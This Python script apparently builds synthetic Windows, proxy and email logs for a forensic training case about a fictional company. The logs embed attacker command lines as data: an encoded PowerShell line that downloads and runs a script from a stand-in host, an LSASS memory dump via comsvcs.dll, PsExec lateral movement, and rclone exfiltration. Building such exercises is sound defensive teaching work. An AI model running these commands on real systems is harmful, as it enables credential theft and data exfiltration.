#!/usr/bin/env python3
"""
Genera los registros SINTÉTICOS del caso "Incidente Talleres Orbe".

Todo es ficticio: empresa, personas, equipos, dominios (.example) e IP de
documentación (RFC 5737). La semilla fija hace que el resultado sea siempre
el mismo, para que cualquiera pueda reproducir el análisis.

Uso:
    python3 generar_datos.py            # escribe en ../datos/
"""
import base64
import csv
import json
import os
import random
from datetime import datetime, timedelta, timezone

random.seed(1117)
AQUI = os.path.dirname(os.path.abspath(__file__))
DATOS = os.path.join(AQUI, "..", "datos")
os.makedirs(DATOS, exist_ok=True)

DIA = datetime(2026, 11, 17, tzinfo=timezone.utc)
INICIO, FIN = DIA.replace(hour=7, minute=30), DIA.replace(hour=11, minute=30)


def ts(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond // 1000:03d}Z"


def t(h, m, s=0, ms=0):
    return DIA.replace(hour=h, minute=m, second=s, microsecond=ms * 1000)


# ---------------------------------------------------------------- inventario
EQUIPOS = {
    "PC-ADM-07": ("10.20.10.37", "lortega"),
    "PC-ADM-03": ("10.20.10.33", "mpardo"),
    "PC-ING-12": ("10.20.10.52", "jrios"),
    "PC-ING-15": ("10.20.10.55", "asoler"),
    "PC-COM-02": ("10.20.10.62", "evidal"),
    "PC-RRHH-01": ("10.20.10.71", "cmarin"),
}
SERVIDORES = {"DC01": "10.20.1.10", "SRV-FILES01": "10.20.1.20", "SRV-ERP01": "10.20.1.30"}
DOMINIO = "ORBE"

win, proxy, mail = [], [], []


def ev(dt, host, channel, event_id, **campos):
    e = {"@timestamp": ts(dt), "host": host, "channel": channel, "event_id": event_id}
    e.update(campos)
    win.append(e)


def sysmon(dt, host, event_id, **campos):
    ev(dt, host, "Microsoft-Windows-Sysmon/Operational", event_id, **campos)


def px(dt, host, user, method, url, dest_ip, status, bytes_out, bytes_in, ua, categoria):
    ip = EQUIPOS.get(host, (SERVIDORES.get(host, ""),))[0]
    proxy.append([ts(dt), ip, host, user, method, url, dest_ip, status, bytes_out, bytes_in, ua, categoria])


UA_NAV = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36"
UA_OFFICE = "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0)"
UA_PS = "Mozilla/5.0 (Windows NT; Windows NT 10.0; es-ES) WindowsPowerShell/5.1.19041"
UA_RCLONE = "rclone/v1.68.1"

SITIOS = [
    ("https://outlook.office365.com/mapi/emsmdb/", "52.97.0.10", "correo"),
    ("https://teams.microsoft.com/api/chatsvc/", "52.113.0.20", "colaboracion"),
    ("https://www.google.com/search", "142.250.0.4", "buscadores"),
    ("https://erp.talleresorbe.example/login", "10.20.1.30", "interno"),
    ("https://intranet.talleresorbe.example/", "10.20.1.40", "interno"),
    ("https://www.boe.es/", "185.73.0.5", "administracion"),
    ("https://www.linkedin.com/feed/", "13.107.42.14", "redes-sociales"),
    ("https://proveedormetal.example/pedidos", "198.51.100.80", "proveedores"),
    ("https://windowsupdate.microsoft.com/", "13.107.4.50", "actualizaciones"),
]

PROCESOS_NORMALES = [
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "C:\\Windows\\explorer.exe", "\"chrome.exe\""),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "C:\\Windows\\explorer.exe", "\"OUTLOOK.EXE\""),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "C:\\Windows\\explorer.exe", "\"EXCEL.EXE\" /dde"),
    ("C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe", "C:\\Windows\\explorer.exe", "Teams.exe --process-start-reason=AutoStart"),
    ("C:\\Windows\\System32\\notepad.exe", "C:\\Windows\\explorer.exe", "notepad.exe"),
    ("C:\\Program Files\\Autodesk\\AutoCAD 2025\\acad.exe", "C:\\Windows\\explorer.exe", "\"acad.exe\""),
]


# ---------------------------------------------------------------- ruido benigno
def ruido():
    for host, (ip, user) in EQUIPOS.items():
        llegada = t(7, 40) + timedelta(minutes=random.randint(0, 50))
        ev(llegada, "DC01", "Security", 4624, TargetUserName=user, TargetDomainName=DOMINIO,
           LogonType=2, IpAddress=ip, WorkstationName=host)
        for _ in range(random.randint(25, 40)):
            d = llegada + timedelta(seconds=random.randint(60, 13000))
            if d > FIN:
                continue
            img, par, cmd = random.choice(PROCESOS_NORMALES)
            img = img.replace("{u}", user)
            sysmon(d, host, 1, User=f"{DOMINIO}\\{user}", Image=img, ParentImage=par, CommandLine=cmd,
                   ProcessId=random.randint(1000, 15000))
        for _ in range(random.randint(70, 110)):
            d = llegada + timedelta(seconds=random.randint(30, 13500))
            if d > FIN:
                continue
            url, dip, cat = random.choice(SITIOS)
            ua = UA_OFFICE if "office365" in url else UA_NAV
            px(d, host, user, random.choice(["GET", "GET", "GET", "POST"]), url, dip, 200,
               random.randint(400, 9000), random.randint(2000, 400000), ua, cat)
    # tareas de los servidores
    for i in range(0, 240, 15):
        d = t(7, 30) + timedelta(minutes=i, seconds=random.randint(0, 50))
        ev(d, "SRV-ERP01", "Security", 4624, TargetUserName="svc-erp", TargetDomainName=DOMINIO,
           LogonType=5, IpAddress="-", WorkstationName="SRV-ERP01")
        ev(d + timedelta(seconds=3), "SRV-FILES01", "Security", 4624, TargetUserName="svc-backup",
           TargetDomainName=DOMINIO, LogonType=3, IpAddress="10.20.1.50", WorkstationName="SRV-BACKUP01")
    # accesos normales a la carpeta compartida
    for host in ("PC-ING-12", "PC-ING-15", "PC-ADM-03"):
        ip, user = EQUIPOS[host]
        for _ in range(4):
            d = t(8, 0) + timedelta(seconds=random.randint(0, 12000))
            ev(d, "SRV-FILES01", "Security", 4624, TargetUserName=user, TargetDomainName=DOMINIO,
               LogonType=3, IpAddress=ip, WorkstationName=host)
    # contraseñas mal escritas (normales)
    for user, host in (("evidal", "PC-COM-02"), ("cmarin", "PC-RRHH-01"), ("evidal", "PC-COM-02")):
        d = t(7, 50) + timedelta(seconds=random.randint(0, 3000))
        ev(d, "DC01", "Security", 4625, TargetUserName=user, TargetDomainName=DOMINIO, LogonType=2,
           IpAddress=EQUIPOS[host][0], WorkstationName=host, FailureReason="%%2313")
    # correo legítimo
    remitentes = [("pedidos@proveedormetal.example", "Pedido confirmado"), ("noreply@boe.es", "Alerta BOE"),
                  ("rrhh@talleresorbe.example", "Calendario laboral 2027"),
                  ("comercial@clienteiberia.example", "Re: oferta 2026-332")]
    for _ in range(36):
        frm, subj = random.choice(remitentes)
        to = random.choice(list(EQUIPOS.values()))[1] + "@talleresorbe.example"
        d = t(7, 30) + timedelta(seconds=random.randint(0, 14000))
        mail.append([ts(d), frm, to, subj, "", "", "pass", "pass", "delivered", round(random.uniform(0.1, 1.5), 1)])


# ---------------------------------------------------------------- el ataque
def ataque():
    victima, (ip_v, user_v) = "PC-ADM-07", EQUIPOS["PC-ADM-07"]
    c2_dom, c2_ip = "cdn-update.example", "203.0.113.45"
    exf_dom, exf_ip = "files-share.example", "198.51.100.23"

    # Día anterior: soporte inicia sesión por RDP con una cuenta privilegiada (credenciales quedan en memoria)
    ev(DIA - timedelta(hours=7, minutes=20), victima, "Security", 4624, TargetUserName="adm.soporte",
       TargetDomainName=DOMINIO, LogonType=10, IpAddress="10.20.10.90", WorkstationName="PC-SOPORTE-01")

    # 1. Correo de phishing desde un dominio parecido al de un proveedor real
    mail.append([ts(t(8, 52, 31)), "facturas@proveedor-metal.example", f"{user_v}@talleresorbe.example",
                 "Factura pendiente 2026-1187", "Factura_2026-1187.docm",
                 "9f2c4e7a1b3d5f6081a2c3e4f5a6b7c8d9e0f1a2b3c4d5e6f708192a3b4c5d6e", "pass", "none", "delivered", 3.1])

    # 2. Ejecución: Word lanza PowerShell oculto y codificado
    stage1 = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update.example/s.ps1')"
    enc = base64.b64encode(stage1.encode("utf-16-le")).decode()
    sysmon(t(9, 13, 58), victima, 1, User=f"{DOMINIO}\\{user_v}",
           Image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
           ParentImage="C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
           CommandLine="\"WINWORD.EXE\" /n \"C:\\Users\\lortega\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\7QK2M1ZD\\Factura_2026-1187.docm\" /o \"\"",
           ProcessId=7412)
    sysmon(t(9, 14, 6), victima, 1, User=f"{DOMINIO}\\{user_v}",
           Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
           ParentImage="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
           CommandLine=f"powershell.exe -nop -w hidden -enc {enc}", ProcessId=8120, ParentProcessId=7412)
    px(t(9, 14, 7), victima, user_v, "GET", f"http://{c2_dom}/s.ps1", c2_ip, 200, 312, 4810, UA_PS, "sin-categoria")
    px(t(9, 14, 40), victima, user_v, "GET", f"http://{c2_dom}/updsvc.exe", c2_ip, 200, 298, 319488, UA_PS, "sin-categoria")
    sysmon(t(9, 14, 41), victima, 11, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
           TargetFilename="C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe", ProcessId=8120)
    sysmon(t(9, 14, 44), victima, 1, User=f"{DOMINIO}\\{user_v}",
           Image="C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe",
           ParentImage="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
           CommandLine="\"C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe\"", ProcessId=8436,
           Hashes="SHA256=4b1d6e0c9a7f3e2d1c0b9a8f7e6d5c4b3a2918f7e6d5c4b3a291807f6e5d4c3b")

    # 3. Persistencia: clave Run
    sysmon(t(9, 15, 2), victima, 13, Image="C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe",
           TargetObject="HKU\\S-1-5-21-3311-1007\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync",
           Details="C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe", ProcessId=8436)

    # 4. Mando y control: balizas HTTPS cada ~60 s hasta la contención
    d = t(9, 15, 10)
    while d < t(11, 20):
        sysmon(d, victima, 3, Image="C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe",
               DestinationIp=c2_ip, DestinationHostname=c2_dom, DestinationPort=443, ProcessId=8436) if random.random() < 0.25 else None
        px(d, victima, user_v, "POST", f"https://{c2_dom}/api/v2/sync", c2_ip, 200,
           random.randint(380, 520), random.randint(140, 260), UA_NAV, "sin-categoria")
        d += timedelta(seconds=60 + random.randint(-6, 6))

    # 5. Reconocimiento
    for i, cmd in enumerate(["whoami /all", "net group \"Domain Admins\" /domain", "nltest /dclist:orbe.local",
                             "net view \\\\SRV-FILES01", "net session"]):
        sysmon(t(9, 31, 12 + i * 9), victima, 1, User=f"{DOMINIO}\\{user_v}", Image="C:\\Windows\\System32\\cmd.exe",
               ParentImage="C:\\Users\\lortega\\AppData\\Roaming\\Microsoft\\updsvc.exe",
               CommandLine=f"cmd.exe /c {cmd}", ProcessId=9000 + i)

    # 6. Acceso a credenciales: volcado de LSASS con comsvcs.dll
    #    (sin privilegios de administrador local no sería posible: el usuario era admin local de su equipo)
    sysmon(t(9, 46, 51), victima, 1, User=f"{DOMINIO}\\{user_v}", Image="C:\\Windows\\System32\\rundll32.exe",
           ParentImage="C:\\Windows\\System32\\cmd.exe",
           CommandLine="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 664 C:\\Users\\Public\\d.dmp full",
           ProcessId=9210)
    sysmon(t(9, 46, 52), victima, 10, SourceImage="C:\\Windows\\System32\\rundll32.exe",
           TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1FFFFF", SourceProcessId=9210)
    sysmon(t(9, 46, 55), victima, 11, Image="C:\\Windows\\System32\\rundll32.exe",
           TargetFilename="C:\\Users\\Public\\d.dmp", ProcessId=9210)
    px(t(9, 49, 20), victima, user_v, "POST", f"https://{c2_dom}/api/v2/upload", c2_ip, 200, 48233472, 310, UA_NAV, "sin-categoria")

    # 7. Movimiento lateral con la cuenta adm.soporte (PsExec)
    ev(t(10, 4, 37), "SRV-FILES01", "Security", 4624, TargetUserName="adm.soporte", TargetDomainName=DOMINIO,
       LogonType=3, IpAddress=ip_v, WorkstationName=victima)
    ev(t(10, 4, 37, 200), "SRV-FILES01", "Security", 4672, SubjectUserName="adm.soporte",
       PrivilegeList="SeDebugPrivilege SeBackupPrivilege SeTakeOwnershipPrivilege")
    ev(t(10, 4, 39), "SRV-FILES01", "System", 7045, ServiceName="PSEXESVC",
       ImagePath="%SystemRoot%\\PSEXESVC.exe", AccountName="LocalSystem")
    for i, f in enumerate(["7za.exe", "rclone.exe", "rc.conf"]):
        sysmon(t(10, 6, 2 + i * 3), "SRV-FILES01", 11, Image="System",
               TargetFilename=f"C:\\ProgramData\\{f}", ProcessId=4)

    # 8. Recolección y compresión cifrada
    sysmon(t(10, 12, 18), "SRV-FILES01", 1, User=f"{DOMINIO}\\adm.soporte", Image="C:\\ProgramData\\7za.exe",
           ParentImage="C:\\Windows\\PSEXESVC.exe",
           CommandLine="C:\\ProgramData\\7za.exe a -mx1 -pOrb3!26 C:\\ProgramData\\bk.7z D:\\Compartido\\Ingenieria\\*",
           ProcessId=5512)
    sysmon(t(10, 36, 50), "SRV-FILES01", 11, Image="C:\\ProgramData\\7za.exe",
           TargetFilename="C:\\ProgramData\\bk.7z", ProcessId=5512)

    # 9. Exfiltración con rclone (46 trozos de 50 MB)
    sysmon(t(10, 38, 2), "SRV-FILES01", 1, User=f"{DOMINIO}\\adm.soporte", Image="C:\\ProgramData\\rclone.exe",
           ParentImage="C:\\Windows\\PSEXESVC.exe",
           CommandLine="C:\\ProgramData\\rclone.exe copy C:\\ProgramData\\bk.7z remote:bk --config C:\\ProgramData\\rc.conf --transfers 4 -q",
           ProcessId=5730)
    d = t(10, 38, 5)
    for i in range(46):
        px(d, "SRV-FILES01", "-", "PUT", f"https://{exf_dom}/upload/bk.7z.part{i:03d}", exf_ip, 200,
           52428800, 512, UA_RCLONE, "almacenamiento-en-la-nube")
        d += timedelta(seconds=18 + random.randint(-2, 3))


ruido()
ataque()
win.sort(key=lambda e: e["@timestamp"])
proxy.sort(key=lambda r: r[0])
mail.sort(key=lambda r: r[0])

with open(os.path.join(DATOS, "windows.ndjson"), "w", encoding="utf-8", newline="\n") as f:
    for e in win:
        f.write(json.dumps(e, ensure_ascii=False) + "\n")
with open(os.path.join(DATOS, "proxy.csv"), "w", encoding="utf-8", newline="") as f:
    w = csv.writer(f)
    w.writerow(["timestamp", "src_ip", "src_host", "user", "method", "url", "dest_ip", "status",
                "bytes_out", "bytes_in", "user_agent", "category"])
    w.writerows(proxy)
with open(os.path.join(DATOS, "correo.csv"), "w", encoding="utf-8", newline="") as f:
    w = csv.writer(f)
    w.writerow(["timestamp", "from", "to", "subject", "attachment", "attachment_sha256", "spf", "dkim", "verdict", "spam_score"])
    w.writerows(mail)

print(f"windows.ndjson: {len(win)} eventos · proxy.csv: {len(proxy)} líneas · correo.csv: {len(mail)} mensajes")
